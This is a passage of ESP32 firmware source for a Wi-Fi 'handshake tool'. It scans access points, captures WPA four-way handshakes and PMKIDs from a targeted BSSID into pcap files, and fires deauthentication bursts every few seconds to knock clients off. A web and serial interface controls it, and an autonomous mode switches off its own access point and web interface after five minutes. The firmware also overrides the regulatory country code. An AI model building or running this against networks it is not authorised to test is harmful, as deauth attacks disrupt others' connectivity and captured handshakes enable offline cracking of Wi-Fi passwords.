         String(WiFi.channel(i)) + ",\"r\":" + String(WiFi.RSSI(i)) + "}";
  }
  j += "]";
  cacheScan(n);
  WiFi.scanDelete();
  esp_wifi_set_channel(apChannel, WIFI_SECOND_CHAN_NONE);
  sendText(200, "application/json", j);
}

static void handleAp() {
  if (capturing || pendingStart || autoMode) {
    sendText(409, "application/json", "{\"err\":\"busy\"}");
    return;
  }
  int ch = server.arg("ch").toInt();
  if (ch < 1 || ch > 13) {
    sendText(400, "application/json", "{\"err\":\"ch\"}");
    return;
  }
  pendingApCh = (uint8_t)ch;
  sendText(200, "application/json", "{\"ok\":1,\"ch\":" + String(ch) + "}");
}

static void handleStatus() {
  String j = "{";
  j += "\"cap\":" + String(capturing ? 1 : 0);
  j += ",\"ch\":" + String(capturing ? tChannel : apChannel);
  j += ",\"ap\":" + String(apChannel);
  j += ",\"auto\":" + String(autoMode ? 1 : 0);
  j += ",\"autoDur\":" + String(autoDur);
  j += ",\"autoLeft\":" + String((unsigned long)autoLeftSec());
  j += ",\"apOn\":" + String((WiFi.getMode() & WIFI_MODE_AP) ? 1 : 0);
  j += ",\"n\":" + String((unsigned long)framesWritten);
  j += ",\"m1\":" + String(haveM1 ? 1 : 0);
  j += ",\"m2\":" + String(haveM2 ? 1 : 0);
  j += ",\"m3\":" + String(haveM3 ? 1 : 0);
  j += ",\"m4\":" + String(haveM4 ? 1 : 0);
  j += ",\"p\":" + String(havePmkid ? 1 : 0);
  j += ",\"err\":" + String((int)lastTxErr);
  j += ",\"ip\":\"" + String(WiFi.softAPIP().toString()) + "\"";
  j += ",\"file\":\"" + String(haveFile ? curFile : "") + "\"";
  j += ",\"ce\":\"" + String(capErr) + "\"";
  uint32_t left = 0;
  if (capturing) {
    uint32_t used = (millis() - capStart) / 1000;
    left = used >= capDur ? 0 : capDur - used;
  }
  j += ",\"left\":" + String(left);
  j += "}";
  sendText(200, "application/json", j);
}

static void handleFiles() {
  String j = "{\"free\":" + String((unsigned long)(LittleFS.totalBytes() - LittleFS.usedBytes())) + ",\"list\":[";
  File root = LittleFS.open("/");
  File f = root.openNextFile();
  bool first = true;
  while (f) {
    if (!f.isDirectory()) {
      String n = f.name();
      if (n.endsWith(".pcap") && !isActiveFile(n)) {
        if (!first) j += ",";
        first = false;
        j += "{\"n\":\"" + jsonEsc(n) + "\",\"s\":" + String((unsigned long)f.size()) + "}";
      }
    }
    f = root.openNextFile();
  }
  j += "]}";
  sendText(200, "application/json", j);
}

static void handleCapture() {
  if (capturing || pendingStart || autoMode) {
    sendText(409, "application/json", "{\"err\":\"busy\"}");
    return;
  }
  uint8_t mac[6];
  if (!parseMac(server.arg("bssid").c_str(), mac) || !validBssid(mac)) {
    sendText(400, "application/json", "{\"err\":\"bssid\"}");
    return;
  }
  int ch = server.arg("ch").toInt();
  if (ch < 1 || ch > 13) ch = 1;
  int dur = server.arg("dur").toInt();
  if (dur < 10) dur = 10;
  if (dur > 600) dur = 600;
  memcpy(pendingBssid, mac, 6);
  pendingCh = ch;
  pendingDur = dur;
  capErr[0] = 0;
  sendText(200, "application/json", "{\"ok\":1}");
  pendingStart = true;
}

static void handleStop() {
  sendText(200, "application/json", "{\"ok\":1}");
  stopCapture();
}

static void handleAuto() {
  if (server.hasArg("off")) {
    bool was = autoMode;
    autoDisable();
    sendText(200, "application/json", was ? "{\"ok\":1}" : "{\"ok\":1,\"err\":\"off\"}");
    return;
  }
  if (capturing || pendingStart) {
    sendText(409, "application/json", "{\"err\":\"busy\"}");
    return;
  }
  int dur = server.hasArg("dur") ? server.arg("dur").toInt() : autoDur;
  if (dur < AUTO_DUR_MIN) dur = AUTO_DUR_MIN;
  if (dur > AUTO_DUR_MAX) dur = AUTO_DUR_MAX;
  sendText(200, "application/json", "{\"ok\":1,\"dur\":" + String(dur) + "}");
  autoEnable((uint16_t)dur);
}

static void handleDownload() {
  String f = server.arg("f");
  if (f.indexOf("..") >= 0 || !f.endsWith(".pcap")) {
    sendText(400, "text/plain", "bad");
    return;
  }
  if (!f.startsWith("/")) f = "/" + f;
  if (capturing && f == curFile) {
    sendText(409, "text/plain", "capture in progress");
    return;
  }
  File file = LittleFS.open(f, "r");
  if (!file) {
    sendText(404, "text/plain", "not found");
    return;
  }
  String name = file.name();
  if (name.startsWith("/")) name = name.substring(1);
  server.sendHeader("Cache-Control", "no-store");
  server.sendHeader("Content-Disposition", "attachment; filename=\"" + name + "\"");
  server.streamFile(file, "application/vnd.tcpdump.pcap");
  file.close();
}

static void handleDelete() {
  String f = server.arg("f");
  if (f.indexOf("..") >= 0 || !f.endsWith(".pcap")) {
    sendText(400, "text/plain", "bad");
    return;
  }
  if (!f.startsWith("/")) f = "/" + f;
  if (capturing && f == curFile) {
    sendText(409, "application/json", "{\"err\":\"busy\"}");
    return;
  }
  bool ok = LittleFS.remove(f);
  if (ok && f == curFile) {
    haveFile = false;
    curFile[0] = 0;
  }
  if (ok) sendText(200, "application/json", "{\"ok\":1}");
  else sendText(404, "application/json", "{\"err\":\"not found\"}");
}

static void serialStatus() {
  uint32_t left = 0;
  if (capturing) {
    uint32_t used = (millis() - capStart) / 1000;
    left = used >= capDur ? 0 : capDur - used;
  }
  Serial.printf("cap=%d ch=%u ap=%u auto=%d autoDur=%u autoLeft=%lu apOn=%d frames=%lu m1=%d m2=%d m3=%d m4=%d pmkid=%d tx=%d left=%lu file=%s free=%lu\n",
                capturing ? 1 : 0, capturing ? tChannel : apChannel, apChannel,
                autoMode ? 1 : 0, (unsigned)autoDur, (unsigned long)autoLeftSec(),
                (WiFi.getMode() & WIFI_MODE_AP) ? 1 : 0, (unsigned long)framesWritten,
                (int)haveM1, (int)haveM2, (int)haveM3, (int)haveM4, (int)havePmkid,
                (int)lastTxErr, (unsigned long)left, haveFile ? curFile : "-",
                (unsigned long)(LittleFS.totalBytes() - LittleFS.usedBytes()));
}

static void serialCmd(char* line) {
  char* op = strtok(line, " \t");
  if (!op) return;
  if (!strcmp(op, "help")) {
    Serial.println("scan                    list APs");
    Serial.println("cap <bssid> <ch> [sec]  capture + deauth (10..600s, default 60)");
    Serial.println("stop                    stop capture");
    Serial.println("status | s              capture state");
    Serial.println("ap [1..13]              set/list Wi-Fi AP channel");
    Serial.println("auto <sec> | auto off   autonomous capture (AP+web off after 5 min)");
    Serial.println("ls                      pcap files (download via http://192.168.4.1)");
    Serial.println("rm <file>               delete pcap");
  } else if (!strcmp(op, "scan")) {
    if (capturing || pendingStart || autoMode) { Serial.println("busy"); return; }
    int n = WiFi.scanNetworks(false, true, false, 200);
    if (n <= 0) {
      WiFi.scanDelete();
      delay(250);
      n = WiFi.scanNetworks(false, true, false, 200);
    }
    if (n < 0) n = 0;
    Serial.printf("found %d\n", n);
    for (int i = 0; i < n; i++) {
      char ss[33];
      translitText(WiFi.SSID(i).c_str(), ss, 32);
      Serial.printf("%2d %-24s %s ch%2d %d\n", i, ss, WiFi.BSSIDstr(i).c_str(), WiFi.channel(i), WiFi.RSSI(i));
    }
    cacheScan(n);
    WiFi.scanDelete();
    esp_wifi_set_channel(apChannel, WIFI_SECOND_CHAN_NONE);
  } else if (!strcmp(op, "ap")) {
    if (capturing || pendingStart || autoMode) { Serial.println("busy"); return; }
    char* chs = strtok(NULL, " \t");
    if (!chs) { Serial.printf("ap channel %u\n", apChannel); return; }
    int ch = atoi(chs);
    if (ch < 1 || ch > 13) { Serial.println("usage: ap [1..13]"); return; }
    if (moveAp((uint8_t)ch)) Serial.println("ap ok (clients dropped, reconnect)");
    else Serial.println("ap channel failed");
  } else if (!strcmp(op, "auto")) {
    char* arg = strtok(NULL, " \t");
    if (!arg) {
      Serial.printf("auto=%d dur=%us left=%lus apOn=%d\n", autoMode ? 1 : 0, (unsigned)autoDur,
                    (unsigned long)autoLeftSec(), (WiFi.getMode() & WIFI_MODE_AP) ? 1 : 0);
      return;
    }
    if (!strcmp(arg, "off")) {
      autoDisable();
      return;
    }
    int dur = atoi(arg);
    if (dur < AUTO_DUR_MIN) dur = AUTO_DUR_MIN;
    if (dur > AUTO_DUR_MAX) dur = AUTO_DUR_MAX;
    autoEnable((uint16_t)dur);
  } else if (!strcmp(op, "cap")) {
    if (capturing || pendingStart || autoMode) { Serial.println("busy"); return; }
    char* mac = strtok(NULL, " \t");
    char* chs = strtok(NULL, " \t");
    char* ds = strtok(NULL, " \t");
    uint8_t m[6];
    if (!mac || !chs || !parseMac(mac, m) || !validBssid(m)) { Serial.println("usage: cap <bssid> <ch> [sec]"); return; }
    int ch = atoi(chs);
    if (ch < 1 || ch > 13) ch = 1;
    int dur = ds ? atoi(ds) : 60;
    if (dur < 10) dur = 10;
    if (dur > 600) dur = 600;
    memcpy(pendingBssid, m, 6);
    pendingCh = ch;
    pendingDur = dur;
    capErr[0] = 0;
    pendingStart = true;
    Serial.printf("queued %02x:%02x:%02x:%02x:%02x:%02x ch%d %ds\n", m[0], m[1], m[2], m[3], m[4], m[5], ch, dur);
  } else if (!strcmp(op, "stop")) {
    if (capturing) stopCapture();
    else if (pendingStart) { pendingStart = false; Serial.println("pending cancelled"); }
    else Serial.println("not capturing");
  } else if (!strcmp(op, "status") || !strcmp(op, "s")) {
    serialStatus();
  } else if (!strcmp(op, "ls")) {
    File root = LittleFS.open("/");
    File f = root.openNextFile();
    int cnt = 0;
    while (f) {
      String n = f.name();
      if (!f.isDirectory() && n.endsWith(".pcap") && !isActiveFile(n)) {
        Serial.printf("%s %u\n", n.c_str(), (unsigned)f.size());
        cnt++;
      }
      f = root.openNextFile();
    }
    if (!cnt) Serial.println("no files");
  } else if (!strcmp(op, "rm")) {
    char* f = strtok(NULL, " \t");
    if (!f) { Serial.println("usage: rm <file>"); return; }
    String path = f;
    if (!path.startsWith("/")) path = "/" + path;
    if (path.indexOf("..") >= 0 || !path.endsWith(".pcap")) { Serial.println("bad name"); return; }
    if (capturing && path == curFile) { Serial.println("busy: capturing"); return; }
    bool ok = LittleFS.remove(path);
    if (ok && path == curFile) {
      haveFile = false;
      curFile[0] = 0;
    }
    Serial.println(ok ? "removed" : "not found");
  } else {
    Serial.printf("unknown: %s (try help)\n", op);
  }
}

static char cmdBuf[80];
static uint8_t cmdLen = 0;
static bool cmdOverflow = false;

static void pollSerial() {
  while (Serial.available() > 0) {
    int c = Serial.read();
    if (c == '\r') continue;
    if (c == '\n') {
      if (cmdOverflow) {
        Serial.println("line too long");
      } else if (cmdLen) {
        cmdBuf[cmdLen] = 0;
        serialCmd(cmdBuf);
      }
      cmdLen = 0;
      cmdOverflow = false;
    } else if (cmdLen < sizeof(cmdBuf) - 1) {
      cmdBuf[cmdLen++] = (char)c;
    } else {
      cmdOverflow = true;
    }
  }
}

// Interrupted captures (reset/power loss) never reach stopCapture and stay as .pcap.part.
static void markBrokenPcaps() {
  File root = LittleFS.open("/");
  if (!root) return;
  for (File f = root.openNextFile(); f; f = root.openNextFile()) {
    if (f.isDirectory()) continue;
    String n = f.name();
    if (!n.startsWith("/")) n = "/" + n;
    if (n.endsWith(".pcap.part")) {
      f.close();
      String m = n.substring(0, n.length() - 10) + "_nowork.pcap";
      if (LittleFS.rename(n, m)) Serial.printf("[cap] broken %s marked nowork\n", n.c_str());
    }
  }
  root.close();
}

void setup() {
  Serial.begin(115200);
  delay(200);
  Serial.printf("\nESP32 handshake tool (%s)\n", ESP.getChipModel());

  if (!LittleFS.begin(true)) Serial.println("LittleFS mount failed");
  markBrokenPcaps();

  WiFi.mode(WIFI_AP_STA);
  // default country "01" allows ch1-11 only; set 13-channel regulatory domain (JP: 1-14, 802.11d off = always)
  esp_err_t cErr = esp_wifi_set_country_code("JP", false);
  if (cErr != ESP_OK) Serial.printf("country set failed %d\n", (int)cErr);
  WiFi.setSleep(false);
  WiFi.softAP(AP_SSID, AP_PASS, 1, 0, 4);
  esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);

  frameQ = xQueueCreate(64, sizeof(Frame));

  server.on("/", handleRoot);
  server.on("/scan", handleScan);
  server.on("/capture", handleCapture);
  server.on("/stop", handleStop);
  server.on("/ap", handleAp);
  server.on("/auto", handleAuto);
  server.on("/status", handleStatus);
  server.on("/files", handleFiles);
  server.on("/download", handleDownload);
  server.on("/delete", handleDelete);
  server.begin();

  Serial.printf("AP %s pass %s  http://%s\n", AP_SSID, AP_PASS, WiFi.softAPIP().toString().c_str());
  Serial.println("serial: help | scan | cap <bssid> <ch> [sec] | stop | status | s | ap [1..13] | auto <sec> | auto off | ls | rm <file>");
}

void loop() {
  server.handleClient();
  pollSerial();

  if (pendingStart) {
    pendingStart = false;
    if (!startCapture(pendingBssid, pendingCh, pendingDur))
      Serial.println("[cap] start failed");
  }

  if (pendingApCh) {
    uint8_t c = pendingApCh;
    pendingApCh = 0;
    if (!moveAp(c)) Serial.println("[ap] channel failed");
  }

  if (capturing) {
    Frame f;
    int drained = 0;
    while (drained < 24 && xQueueReceive(frameQ, &f, 0) == pdTRUE) {
      writeRecord(f.data, f.len);
      drained++;
    }
    if (complete || diskFull || (millis() - capStart) >= capDur * 1000UL) {
      stopCapture();
    } else if (millis() - lastDeauth > 2500) {
      lastDeauth = millis();
      deauthBurst();
    }
  }

  autoStep();
}
